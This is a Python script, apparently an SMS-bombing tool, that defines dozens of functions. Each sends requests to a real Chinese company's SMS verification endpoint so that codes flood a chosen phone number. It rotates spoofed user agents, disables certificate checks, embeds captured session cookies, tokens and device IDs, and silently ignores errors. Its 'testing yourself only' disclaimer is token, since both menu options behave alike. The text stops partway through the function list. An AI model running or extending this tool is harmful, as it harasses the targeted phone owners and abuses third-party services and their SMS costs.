import requests
import json
import time
import random
import base64
import uuid
import string
import webbrowser
requests.packages.urllib3.disable_warnings()
COLOR_GREEN = '\x1b[92m'
COLOR_YELLOW = '\x1b[93m'
COLOR_RESET = '\x1b[0m'
print(f'\n{COLOR_YELLOW}=================================================={COLOR_RESET}')
print(f'{COLOR_GREEN}请仔细阅读以下内容！{COLOR_RESET}')
print(f'{COLOR_GREEN}仅供学习交流 仅供测试自己！{COLOR_RESET}')
print(f'{COLOR_GREEN}恶意使用他人后果自负!{COLOR_RESET}')
print(f'{COLOR_YELLOW}=================================================={COLOR_RESET}\n')
print(f'{COLOR_YELLOW}1. 仅供测试自己！{COLOR_RESET}')
print(f'{COLOR_YELLOW}2. 进入短信测压参考{COLOR_RESET}')
menu_choice = input(f'\n{COLOR_YELLOW}请输入跳转选择：{COLOR_RESET}').strip()
if menu_choice == '1':
    print(f'{COLOR_YELLOW}仅供测试自己{COLOR_RESET}')
else:
    print(f'{COLOR_YELLOW}仅供测试自己{COLOR_RESET}')

def helper_01():
    v3 = ['Mozilla/5.0 (Linux; Android 16; PKW110 Build/BP2A.250605.015; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0', 'Mozilla/5.0 (Linux; Android 15; OPD2404 Build/UKQ1.231108.001) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36', 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36']
    return random.choice(v3)

def helper_02(v4, phone):
    v6 = ['13800000000', '15915637092', '15915637093', '15915637098', '13800000002', '13856312354', '13000000000']
    for v7 in v6:
        if v7 in v4:
            return v4.replace(v7, phone)
    return v4

def helper_03(v8, v9, v10):
    return '\n'.join([v8[v34:v34 + v9] for v34 in range(0, len(v8), v9)])

def helper_04():
    return str(uuid.uuid4()).replace('-', '').upper()

def send_001(phone):
    v11 = 'https://asms-m.isignet.cn:7676/ASMSServer/user/sendVerifyCode'
    v12 = {'User-Agent': helper_01(), 'Content-Type': 'application/json', 'Referer': 'https://servicewechat.com/wxc15545eddbffa68f/23/page-frame.html'}
    v13 = {'mobile': phone, 'version': '1.0'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_002(phone):
    v11 = f'https://passport.fanli.com/mobileapi/i/user/mobileFastReg?jsoncallback=jQuery21107878787528225448_1752429344083&mobile={phone}&countrycode=86&mobilestep=1&_=1752429344086'
    v12 = {'User-Agent': helper_01(), 'X-Requested-With': 'com.fanli.android.apps', 'Referer': 'https://m.fanli.com/'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_003(phone):
    v11 = 'https://pub.yaofangwang.com/4000/4000/0/guest.account.sendSMS'
    v14 = {'mobile': phone, 'type': '1', 'get_from': 'wx_miniapp_1', '__client': 'app_wx', 'app_version': '7.1.59', 'osVersion': 'miniapp', 'deviceName': 'OPD2404', 'os': 'android', 'version': '8.0.63', 'market': 'OnePlus', 'networkType': 'true', 'lat': '31.221140483329414', 'lng': '121.54408972227351', 'user_city_name': '上海市', 'user_region_id': '', 'idfa': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ', 'device_no': 'wx_0e1Y0WZv3PVNI53p184w3mWmrZ0Y0WZZ'}
    v12 = {'content-type': 'application/json', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx22c626a6d6d0f593/230/page-frame.html', 'Cookie': '', 'User-Agent': helper_01()}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_004(phone):
    v11 = 'https://weapp.91160.com/user/sendRegisterSms.html'
    v14 = {'token': '2da08e26e3c6a3d7efd10df71344bc96', 'user_id': '258636457', 'user_key': 'def0099a78949369cf609a1a7f4328f0HlgOKOrd20251101034653', 'phone': phone, 'type': 'bind', 'captcha': '', 'cid': '100012084', 'channelId': '100012084'}
    v12 = {'content-type': 'application/json;charset=UTF-8', 'traceid': 'guahao/account/person/phone_cd267a6b-17dd-4965-9e84-1ba5a7202971-1759348076080', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wx41d50f4960b90df8/417/page-frame.html', 'Cookie': 'PHPSESSID=agh9ou5l00t89t7jpv9roi4n16; city_info=a%3A32%3A%7Bs%3A7%3A%22area_id%22%3Bi%3A3172%3Bs%3A6%3A%22areaId%22%3Bi%3A3172%3Bs%3A9%3A%22parent_id%22%3Bi%3A3157%3Bs%3A8%3A%22parentId%22%3Bi%3A3157%3Bs%3A9%3A%22area_name%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A8%3A%22areaName%22%3Bs%3A6%3A%22%E6%BE%84%E8%BF%88%22%3Bs%3A7%3A%22t_level%22%3Bi%3A100%3Bs%3A6%3A%22tLevel%22%3Bi%3A100%3Bs%3A7%3A%22id_path%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A6%3A%22idPath%22%3Bs%3A12%3A%221%2C3157%2C3172%2C%22%3Bs%3A8%3A%22position%22%3Bi%3A50%3Bs%3A7%3A%22is_used%22%3Bi%3A1%3Bs%3A6%3A%22isUsed%22%3Bi%3A1%3Bs%3A8%3A%22log_stat%22%3Bi%3A0%3Bs%3A7%3A%22logStat%22%3Bi%3A0%3Bs%3A10%3A%22area_level%22%3Bs%3A1%3A%223%22%3Bs%3A9%3A%22areaLevel%22%3Bs%3A1%3A%223%22%3Bs%3A8%3A%22pos_name%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A7%3A%22posName%22%3Bs%3A6%3A%22%E5%8D%8E%E5%8D%97%22%3Bs%3A3%3A%22hot%22%3Bs%3A1%3A%220%22%3Bs%3A3%3A%22map%22%3Bs%3A20%3A%22110.006754%2C19.738521%22%3Bs%3A9%3A%22area_code%22%3Bs%3A3%3A%22cmx%22%3Bs%3A8%3A%22areaCode%22%3Bs%3A3%3A%22cmx%22%3Bs%3A7%3A%22is_show%22%3Bi%3A1%3Bs%3A6%3A%22isShow%22%3Bi%3A1%3Bs%3A5%3A%22i_key%22%3Bs%3A1%3A%22C%22%3Bs%3A4%3A%22iKey%22%3Bs%3A1%3A%22C%22%3Bs%3A9%3A%22mark_city%22%3Bi%3A0%3Bs%3A8%3A%22markCity%22%3Bi%3A0%3Bs%3A4%3A%22norm%22%3Bs%3A12%3A%22469023000000%22%3Bs%3A8%3A%22unit_sum%22%3Bi%3A9%3Bs%3A7%3A%22unitSum%22%3Bi%3A9%3B%7D; __jsluid_s=332d62db6b38df5af8d84dc3cbfecc4b', 'User-Agent': helper_01()}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_005(phone):
    v11 = 'https://hyqb.jinnuodai.com.cn/api/v2/sms/send'
    v12 = {'Connection': 'Keep-Alive', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip', 'Authorization': '', 'distributorId': '289', 'tag': 'sbqb-speed', 'Content-Type': 'application/json;charset=utf-8;', 'User-Agent': helper_01()}
    v14 = {'phone': phone}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_006(phone):
    v11 = 'https://m.touker.com/account/stock/guide/index/sendSmsCode.do'
    v12 = {'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Pragma': 'no-cache', 'Cache-Control': 'no-cache', 'sec-ch-ua-platform': '"Android"', 'X-Requested-With': 'XMLHttpRequest', 'sec-ch-ua': '"Chromium";v="130", "Android WebView";v="130", "Not?A_Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://m.touker.com', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://m.touker.com/account/stock/guide/index.htm?referrer=https://m.touker.com/hbzqkhview/index.html', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'acw_tc=0a5cc91617613252880581805efe76563a0f06a09fff5298a7eb35877d4ac3; _b_=e768bf6f-a4fc-4de5-941d-e500a59d48128E01CE61; deviceInfo=%7B%22macAddress%22%3A%22%22%2C%22systemName%22%3A%22Android%22%2C%22model%22%3A%22%22%2C%22appVerion%22%3A%2215%22%2C%22localizedModel%22%3A%22%22%2C%22uuid%22%3A%22%22%2C%22systemVersion%22%3A%2215%22%2C%22phoneNum%22%3A%22%22%2C%22ipAdress%22%3A%22%22%2C%22idfa%22%3A%22%22%2C%22imsi%22%3A%22%22%2C%22iccid%22%3A%22%22%2C%22rmpn%22%3A%22%22%2C%22dev%22%3A%22HB-H5%22%7D; sajssdk_2015_cross_new_user=1; sensorsdata2015jssdkcross=%7B%22distinct_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%2C%22first_id%22%3A%22%22%2C%22props%22%3A%7B%22%24latest_traffic_source_type%22%3A%22%E7%9B%B4%E6%8E%A5%E6%B5%81%E9%87%8F%22%2C%22%24latest_search_keyword%22%3A%22%E6%9C%AA%E5%8F%96%E5%88%B0%E5%80%BC_%E7%9B%B4%E6%8E%A5%E6%89%93%E5%BC%80%22%2C%22%24latest_referrer%22%3A%22%22%7D%2C%22identities%22%3A%22eyIkaWRlbnRpdHlfY29va2llX2lkIjoiMTlhMTcyYjBkMjk4MjktMDQ4Y2FkNTVlNTJiYzE0LTE3MTMxMDRhLTkyMzU0NC0xOWExNzJiMGQyYjY3YiJ9%22%2C%22history_login_id%22%3A%7B%22name%22%3A%22%22%2C%22value%22%3A%22%22%7D%2C%22%24device_id%22%3A%2219a172b0d29829-048cad55e52bc14-1713104a-923544-19a172b0d2b67b%22%7D; partnerCode=', 'User-Agent': helper_01()}
    v15 = {'phone': phone, 'deviceUUID': 'v1__PImPF1SOA0x3wvaJrHJZEA'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_007(phone):
    v11 = 'https://unifyapp.guominpension.com/publicapi/unifyapp-admin/app/sendCheckSmsCode'
    v12 = {'Connection': 'Keep-Alive', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8', 'lockandlock': 'xxx', '_ZaServerEncrypt': '1', '_IsZaWebEncrypt': '1', '_ZaGateWayEncrypt': '0', 't': 'android', 'dslDeviceID': '9f4ed233-6a29-43d7-8a8a-0e71f22df7c7', 'v': '1.6.1', 'appPushToken': '022205e64067ef434c45646c33683f39b443', 'osVersion': '15', 'osDevice': 'OPD2404', 'deviceId': '19b9dea7fb19a3a8', 'zaid': '19b9dea7fb19a3a8', 'bizOrigin': 'oppo', 'traceId': 'be3739c7-3329-446e-abc1-063317579a14', 'appCode': 'com.guomin.insurance', 'idfa': '19b9dea7fb19a3a8', 'sign': 'cc37988c6af6bebbcc5c40a54839e404', 'User-Agent': helper_01()}
    v13 = {'msgType': '01', 'mobile': phone}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_008(phone):
    v11 = f'https://ptlogin.4399.com/oauth2/sendPhoneLoginCode.do?phone={phone}&v=1'
    v12 = {'Host': 'ptlogin.4399.com', 'Connection': 'keep-alive', 'User-Agent': helper_01(), 'Accept': '*/*', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://ptlogin.4399.com/oauth2/authorize.do?client_id=a9a16636dbaeb917e2ffb16f0d52006e&redirect_uri=https%3A%2F%2Fh.api.4399.com%2FunifiedLogin%2Fuser%2Flogin%2Fcallback%3FcallbackUrl%3Dhttps%253A%252F%252Fh.4399.com%252Fwap%252Fuser.htm&response_type=token&show_ext_login=true&loginRealNameLevel=4&regRealNameLevel=4', 'Accept-Encoding': 'gzip, deflate, br', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': '_4399stats_vid=1780846153788791; USESSIONID=30e0f9de-d91a-441e-b9dd-e3bc87485658'}
    try:
        requests.get(v11, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_009(phone):
    v11 = 'https://yun-api.startupfun.cn/api/v1/user/mobile/get_verify_code'
    v14 = {'appId': 'wxbfd55a2196642168', 'ci': 'e95cd2e0-ea60-11f0-8cb7-b718e17888fd', 'cp': 'w', 'cv': '3.8.8', 'wpcp': '', 'wxSource': 'wx'}
    v16 = {'deviceId': 'o2HBJNZBAmbC3ao6M', 'mobile': phone, 'type': 1, 'uid': '', 'cp': 'w', 'ci': 'e95cd2e0-ea60-11f0-8cb7-b718e17888fd', 'cv': '3.8.8', 'appId': 'wxbfd55a2196642168', 'wxSource': 'wx', 'wpcp': ''}
    v12 = {'Content-Type': 'application/json', 'uid': '', 'X-Tuiwen-Token': '', 'charset': 'utf-8', 'Referer': 'https://servicewechat.com/wxbfd55a2196642168/186/page-frame.html', 'User-Agent': helper_01()}
    try:
        requests.post(v11, params=v14, json=v16, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_010(phone):
    v11 = 'https://jdapi.jd100.com/uc/v1/getSMSCode'
    v14 = {'account': phone, 'sign_type': '1', 'use_type': '4', 'time': str(int(time.time() * 1000))}
    v12 = {'Host': 'jdapi.jd100.com', 'Connection': 'keep-alive', 'User-Agent': helper_01(), 'content-type': 'application/x-www-form-urlencoded', 'Accept': '*/*', 'Origin': 'https://mbpgld.jd100.com', 'Sec-Fetch-Site': 'same-site', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://mbpgld.jd100.com/', 'Accept-Encoding': 'gzip, deflate, br', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        requests.get(v11, params=v14, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_011(phone):
    v11 = 'http://www.9377.com/h5/register.php'
    v12 = {'Host': 'www.9377.com', 'Connection': 'keep-alive', 'Accept': 'application/json, text/javascript, */*; q=0.01', 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x6309062b) XWEB/9079', 'Content-Type': 'application/x-www-form-urlencoded', 'Origin': 'http://www.9377.com', 'Referer': 'http://www.9377.com/', 'Accept-Encoding': 'gzip, deflate', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7', 'Cookie': 'SESSID=51thqb5me77g9vbisv45l001u7; dwby_ad_dialog=1735738330480'}
    v15 = {'do': 'register', 'cellphone': '1', 'send_captcha': 'sent', 'tel': phone}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_012(phone):
    v11 = 'https://w.chengtakj.com/api/wapp/common/sms'
    v12 = {'X-Requested-With': 'XMLHttpRequest', 'Content-Type': 'application/json; charset=UTF-8', 'User-Agent': 'Mozilla/5.0 (Linux; Android 13; SM-G9910) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.58 Mobile Safari/537.36', 'Host': 'w.chengtakj.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v14 = {'phone': phone, 'type': '1'}
    try:
        requests.get(v11, headers=v12, params=v14, timeout=10, verify=False)
    except:
        pass

def send_013(phone):
    v11 = 'https://api.sdbao.com/api/account/v3/verify-code-send'
    v17 = str(int(time.time() * 1000))
    v12 = {'api-version': '2', 'app-time': v17, 'appVersion': '3.9.6', 'AuthorizationV2': '', 'app-id': 'android', 'channelType': 'app_android_oppo', 'deviceId': '19f6882bf5abd894', 'platform': '3', 'uniqueId': '19f6882bf5abd894', 'user-agent': '[Wifi;RMX3708;Android;34;1240*2660*560;app_android_oppo;zh]', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'api.sdbao.com', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    v13 = {'api-version': '2', 'app-time': v17, 'appVersion': '3.9.6', 'AuthorizationV2': '', 'app-id': 'android', 'channelType': 'app_android_oppo', 'deviceId': '19f6882bf5abd894', 'platform': '3', 'uniqueId': '19f6882bf5abd894', 'user-agent': '[Wifi;RMX3708;Android;34;1240*2660*560;app_android_oppo;zh]', 'mobile': phone, 'key': 'REG-CFANPBDE'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_014(phone):
    v11 = 'https://wechat.todesk.com/api/phone/phonecode'
    v15 = {'phone': phone}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_075(phone):
    v11 = 'https://wappass.baidu.com/wp/api/login/sms'
    v15 = {'staticpage': 'https://icash.baidu.com/static/hiloan/app/static/login/v3Jump.html', 'charset': 'UTF-8', 'tpl': 'fbuym', 'apiver': 'v3', 'tt': '1523953619675', 'username': phone, 'dialogVerifyCode': '', 'vcodesign': '', 'vcodestr': '', 'countrycode': '', 'ctype': '', 'dv': 'tk0.44914422713025791523953610678@gge0lq7k3YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0lp6hi76JYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0d769i76DYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0~tkLi760YtmzBBH76D4aItHaIsGa1NGzXsOHVAk0PtxFi76KYtmzBBH76D4aItHaIsGa1NGzXsOHVAk0'}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_016(phone):
    v11 = 'https://ggr.jiliguala.com/api/user/sms'
    v14 = {'mobile': phone, 'nonce': '1B3B0C71B5E74FBF8187A31EB4D08752'}
    try:
        requests.get(v11, params=v14, timeout=10, verify=False)
    except:
        pass

def send_017(phone):
    v11 = 'https://id.kuaishou.com/pass/kuaishou/sms/requestMobileCode'
    v15 = {'sid': 'kuaishou.recharge.web', 'phone': phone, 'type': '53', 'countryCode': '+86'}
    try:
        requests.post(v11, data=v15, timeout=15, verify=False)
    except:
        pass

def send_018(phone):
    v11 = 'https://id.app.acfun.cn/rest/web/sms/send'
    v15 = {'type': '39', 'countryCode': '+86', 'phone': phone}
    v12 = {'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=15, verify=False)
    except:
        pass

def send_019(phone):
    v11 = 'https://www.mysmp.cn/xhaiapi/apiservice/auth/sendAuthCode'
    v13 = {'mobile': phone, 'type': '1'}
    v12 = {'User-Agent': 'okhttp-okgo/jeasonlzy', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Accept-Language': 'zh-CN,zh;q=0.8', 'apiInfo': '{"appId":"1","brand":"luoyue","buildVersion":"1","channel":"4","model":"PJE110","osInfo":"","phone":"","plat":"android","platformCode":"android","version":"1.0.0","userId":0}', 'Authorization': ''}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_020(phone):
    v11 = 'https://ai-entity.cremomo.cn/user/send_code'
    v18 = base64.b64encode(phone.encode()).decode()
    v14 = {'platform': 'android', 'os_version': '16', 'mode': 'PJE110', 'firm': 'OnePlus', 'channel': '413415', 'version_code': '1.0.0.1'}
    v13 = {'itu_code': '+86', 'phone': v18, 'product_name': 'CreMoMo'}
    v12 = {'User-Agent': 'okhttp/4.8.0', 'Content-Type': 'application/json; charset=UTF-8', 'timezone-name': 'Asia/Shanghai', 'timezone': '480', 'accept-language': 'zh-CN'}
    try:
        requests.post(v11, params=v14, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_021(phone):
    v11 = 'https://ziyue.中国/index/sendcode'
    v13 = {'uszh': {'user_sjh': phone, 'user_zh': '', 'user_pas': '', 'code': ''}, 'phone': phone}
    v12 = {'Host': 'ziyue.xn--fiqs8s', 'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app Html5Plus/1.0 (Immersed/40.0)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'Cookie': 'PHPSESSID=68d3fd11828f720fbfff7eb20b14e6f4'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_022(phone):
    v11 = 'https://app.kayouxkd.com/kayou-app/api/v1//sms/aliSend'
    v13 = {'mobile': phone, 'client': '1', 'event': 'login', 'cid': '2eef15a5bedd53323bfd7b66bd35239cb'}
    v12 = {'User-Agent': 'okhttp/3.14.9', 'Accept-Encoding': 'gzip', 'token': '', 'type': 'Android', 'version': '1.0.3', 'versionnum': '103'}
    try:
        requests.post(v11, data=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_023(phone):
    v11 = 'https://hs-fpv.com/api/v1/auth/sms/send'
    v13 = {'phone': phone, 'scene': 'login'}
    v12 = {'User-Agent': 'Dart/3.12 (dart:io)', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'x-app-flavor': 'prod', 'x-app-version': '0.2.31'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_024(phone):
    v11 = 'https://dhhapi.gean5.top/api/app/user/sendSmsCode'
    v13 = {'mobile': phone}
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 (Immersed/40.0) Html5Plus/1.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'token': ''}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_025(phone):
    v11 = 'https://hmdj.genesisnode1.cn/prod-api/sms/sendCode'
    v13 = {'mobile': phone}
    v12 = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36 uni-app (Immersed/40.0) Html5Plus/1.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json;charset=utf-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_026(phone):
    v11 = 'https://api.sxqqh.cn/api/user/SendPhoneMsg'
    v13 = {'PhoneNo': phone, 'AreaId': '08daf9e350584df78aee7239985b7658', 'SourceType': '注册'}
    v12 = {'User-Agent': 'okhttp/4.9.0', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_027(phone):
    v11 = 'https://zfs.601book.com/api/fastApp/nologin/sendSms'
    v14 = {'phone': phone, 'appId': 'com.youmai.fan', 'replaceShortDramaWithVideo': '0', 'channelNum': '600001'}
    v12 = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'access_token': '161478025_975c7926a89c44528f83942a9f791852', 'version': '1.2.0.1', 'package_name': '', 'Content-Type': 'application/x-www-form-urlencoded'}
    try:
        requests.post(v11, data=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_028(phone):
    v11 = 'https://www.hengxingai.net/v2/login/getLoginCode'
    v13 = {'user_login': phone}
    v12 = {'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 16; PJE110 Build/TP1A.220905.001)', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json', 'TE': 'gzip, deflate; q=0.5'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_029(phone):
    v11 = 'https://appapi.cqryjkxxzx.top/App/SendSMS'
    v14 = {'mobile': phone}
    v12 = {'User-Agent': 'okhttp/4.12.0', 'Accept-Encoding': 'gzip', 'x-market': 'qh', 'content-length': '0'}
    try:
        requests.post(v11, params=v14, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_030(phone):
    v11 = 'https://fly.daoran.tv/API_UBP/send/login/code'
    v13 = {'phoneNumber': phone, 'project': 'lyhxcx', 'userId': '215d049b47e9e4f4666bf96848ad2775', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'item': 'o3'}
    v12 = {'User-Agent': 'okhttp/3.12.10', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'md5': 'SkvyrWqK9QHTdCT12Rhxunjx+WwMTe9y4KwgeASFDhbYabRSPskR0Q==', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'project': 'lyhxcx', 'item': 'o3', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'JSESSIONID=D0EAFF1A08B9B982AFBF962462F46C7C'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_031(phone):
    v11 = 'https://www.shengyinjiazhi.com/api/captchaSms'
    v13 = {'phonenumber': phone}
    v12 = {'User-Agent': 'uni-app-x/5.04', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'authorization': 'Bearer', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        requests.post(v11, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_032(phone):
    v11 = 'https://cloud.ace-bot.cn/api/user/InviteRegSendSms'
    v15 = {'tel': phone, 'skip_existence_check': 'false', 'skip_claim_check': 'false', 'invited': '658449'}
    v12 = {'Host': 'cloud.ace-bot.cn', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Linux"', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.200 Safari/537.36 VivoBrowser/6.0.0.7 DeviceType/tablet', 'Accept': 'application/json, text/plain, */*', 'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', 'Content-Type': 'application/x-www-form-urlencoded', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://cloud.ace-bot.cn', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://cloud.ace-bot.cn/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        requests.post(v11, data=v15, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_033(phone):
    v11 = f'https://api.xiawen.tv/api/v1/user/sendsms/forLogin?countryCallingCode=%2B86&phoneNumber={phone}'
    v12 = {'version': 'a_22590', 'version-name': '1.7.4', 'channel': 'vivo', 'app-type': 'ztv', 'User-Agent': 'ZTV/1.7.4 (iPA2375; Android 14; Scale/2.00)', 'said': '247eb0d5160bb45f', 'di': 'uTbdelO9VSZGqn0xXzUetBb9B5uMfBt0xtmhY4cehPw=', 'rp': 'NpC8e5Kk7f4eVGj19AYEU3ip8uU6SY9ivpWcBjtGqdmp6tJqG8iuLepBAOxK3OMlGJFC2G1l3bHN3L37Zmp6KbCIo6o5jpCpK/kWYLbdCjItTpfIeOMbiOfvYO76lj59pvSABU687lYsAwjnqH3l695jPXL3fyLFkuS0KT8ZZ9452I1aS/Smq+KQlFDC2ZCSERAJNTrwH2EXr9xOv5jAjJc1SgPidLPr1HpWXPjl+ndzbdreB3sSupkgN1Z7/LtCpPcKK7mrV6sW1VdComgFKgQ2S52oiPlPFS3UL4JTyiwdsiEJ3qzV2EBMt0qQiAuZUHIDSg1n9L7EKlJTIY7MzIK0b1/uz4YsA1r9zF1QYZFGyfER9GLJjuNoYk+BMa9Tv1BnrNrtKrmrBRyPtYX8upL7iyZWl0KXhpOeboW5FYl5UE4yNGeA5rpWqsz8/UAyxrabLEI5dbGFc45xBPceM+zlFFSViwqSuhd2n0CYXTOiHzzf/ewtbAQkppxlj7pmWQgn+4ud+T/AMjhC0dG0kQ==', 'Host': 'api.xiawen.tv', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        requests.get(v11, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_034(phone):
    v11 = 'https://mec.yto.net.cn/api/loginsendsms'
    v14 = {'username': phone}
    v13 = {'username': phone}
    v12 = {'Accept': 'application/json', 'source': 'ANDROID', 'Accept-Language': 'zh_CN', 'jwt-token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'mec.yto.net.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    try:
        requests.post(v11, params=v14, json=v13, headers=v12, timeout=10, verify=False)
    except:
        pass

def send_035(phone):
    v11 = 'https://www.xizai.com/trade/api/sendvcode'
